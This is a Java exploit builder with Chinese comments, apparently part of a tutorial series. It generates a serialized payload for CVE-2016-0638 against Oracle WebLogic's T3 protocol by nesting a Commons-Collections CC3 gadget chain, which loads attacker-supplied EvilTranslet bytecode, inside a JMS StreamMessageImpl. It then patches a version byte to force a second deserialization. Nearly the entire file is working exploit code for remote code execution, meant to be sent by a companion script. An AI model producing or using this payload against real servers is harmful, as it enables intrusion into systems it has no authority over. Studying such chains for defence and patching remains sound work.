// 需要引入 weblogic.server.merged.jar 和 javax.jms_1.1.4.jar 才能使用这三个类来包装内层 CC3 对象图。
import weblogic.jms.common.PayloadFactoryImpl;
import weblogic.jms.common.PayloadStream;
import weblogic.jms.common.StreamMessageImpl;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.map.LazyMap;

import javax.xml.transform.Templates;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.io.FileOutputStream;
import java.io.ObjectOutputStream;
import java.io.IOException;
import java.lang.annotation.Retention;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;
import java.util.Map;

public class T3Cve20160638PayloadBuilder {
    public static void main(String[] args) throws Exception {
        // 参数 1 是输出的外层 payload 文件，最终交给 send_t3.py 发送。
        String output = args.length > 0 ? args[0] : "payload.ser";

        // 参数 2 是 EvilTranslet.class，和前面 CC3 示例一样。
        String transletClass = args.length > 1 ? args[1] : "../EvilTranslet.class";

        // 第一步：先构造内层 CC3 对象图，我们把前面构造 CC3 Payload 的方法封装在 buildCc3Payload 中
        Object innerCc3Payload = buildCc3Payload(transletClass);

        // 第二步：先把内层 CC3 对象图序列化成 byte[]。
        byte[] innerBytes;
        try (ByteArrayOutputStream byteStream = new ByteArrayOutputStream();
             ObjectOutputStream objectStream = new ObjectOutputStream(byteStream)) {
            objectStream.writeObject(innerCc3Payload);
            innerBytes = byteStream.toByteArray();
        }

        // 第三步：构造 WebLogic JMS 内部使用的 PayloadStream。格式是： 数据长度 + 数据
        byte[] payloadBytes;
        try (ByteArrayOutputStream byteStream = new ByteArrayOutputStream();
             DataOutputStream dataStream = new DataOutputStream(byteStream)) {
            dataStream.writeInt(innerBytes.length);
            dataStream.write(innerBytes);
            payloadBytes = byteStream.toByteArray();
        }

        // 第四步：构造外层 StreamMessageImpl 并嵌入内层 CC3 对象图序列化数据。先创建一个 StreamMessageImpl 实例。
        StreamMessageImpl wrapper = new StreamMessageImpl();

        // 把格式化处理后的内层的序列化数据写入 wrapper 的 payload 字段。
        PayloadStream payload = (PayloadStream) PayloadFactoryImpl.createPayload(
                new DataInputStream(new ByteArrayInputStream(payloadBytes))
        );
        wrapper.setPayload(payload);

        // 第五步：先按 WebLogic 当前版本正常序列化外层 StreamMessageImpl。
        byte[] outerBytes;
        try (ByteArrayOutputStream byteStream = new ByteArrayOutputStream();
             ObjectOutputStream objectStream = new ObjectOutputStream(byteStream)) {
            objectStream.writeObject(wrapper);
            outerBytes = byteStream.toByteArray();
        }

        // 第六步：把 StreamMessageImpl 的消息体版本从 3 改成 1。
        // StreamMessageImpl.readExternal() 中只有版本号为 1 的分支会触发二次反序列化。
        int bodyVersionOffset = findBodyVersionOffset(outerBytes, innerBytes.length);
        outerBytes[bodyVersionOffset] = 1;

        try (FileOutputStream out = new FileOutputStream(output)) {
            out.write(outerBytes);
        }

        System.out.println(output);
    }

    // 查找 StreamMessageImpl 消息体版本号的偏移量。
    private static int findBodyVersionOffset(byte[] outerBytes, int innerLength)
            throws IOException {
        byte[] marker = new byte[]{
            3,
            (byte) (innerLength >>> 24),
            (byte) (innerLength >>> 16),
            (byte) (innerLength >>> 8),
            (byte) innerLength,
            (byte) 0xac,
            (byte) 0xed,
            0,
            5
        };

        for (int i = 0; i <= outerBytes.length - marker.length; i++) {
            boolean matched = true;
            for (int j = 0; j < marker.length; j++) {
                if (outerBytes[i + j] != marker[j]) {
                    matched = false;
                    break;
                }
            }
            if (matched) {
                return i;
            }
        }

        throw new IOException("StreamMessageImpl body version marker not found");
    }

    private static Object buildCc3Payload(String transletClass) throws Exception {
        byte[] bytecode = Files.readAllBytes(Paths.get(transletClass));

        TemplatesImpl templates = new TemplatesImpl();
        setField(templates, "_bytecodes", new byte[][]{bytecode});
        setField(templates, "_name", "CVE20160638");
        setField(templates, "_tfactory", new TransformerFactoryImpl());

        Transformer[] realTransformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(new Class[]{Templates.class}, new Object[]{templates})
        };

        // 先放无害 Transformer，避免本地构造 payload 时提前触发。
        Transformer chain = new ChainedTransformer(
                new Transformer[]{new ConstantTransformer(1)}
        );

        Map lazyMap = LazyMap.decorate(new HashMap(), chain);

        Constructor<?> handlerConstructor = Class.forName(
                "sun.reflect.annotation.AnnotationInvocationHandler"
        ).getDeclaredConstructor(Class.class, Map.class);
        handlerConstructor.setAccessible(true);

        InvocationHandler innerHandler = (InvocationHandler) handlerConstructor.newInstance(Retention.class, lazyMap);

        Map proxy = (Map) Proxy.newProxyInstance(
                T3Cve20160638PayloadBuilder.class.getClassLoader(),
                new Class[]{Map.class},
                innerHandler
        );

        Object outerHandler = handlerConstructor.newInstance(Retention.class, proxy);

        // 对象图搭完以后再替换真实 Transformer 链。
        // 这样只有目标反序列化 innerCc3Payload 时才会触发。
        setField(chain, "iTransformers", realTransformers);
        return outerHandler;
    }

    private static void setField(Object target, String name, Object value) throws Exception {
        Field field = target.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(target, value);
    }
}
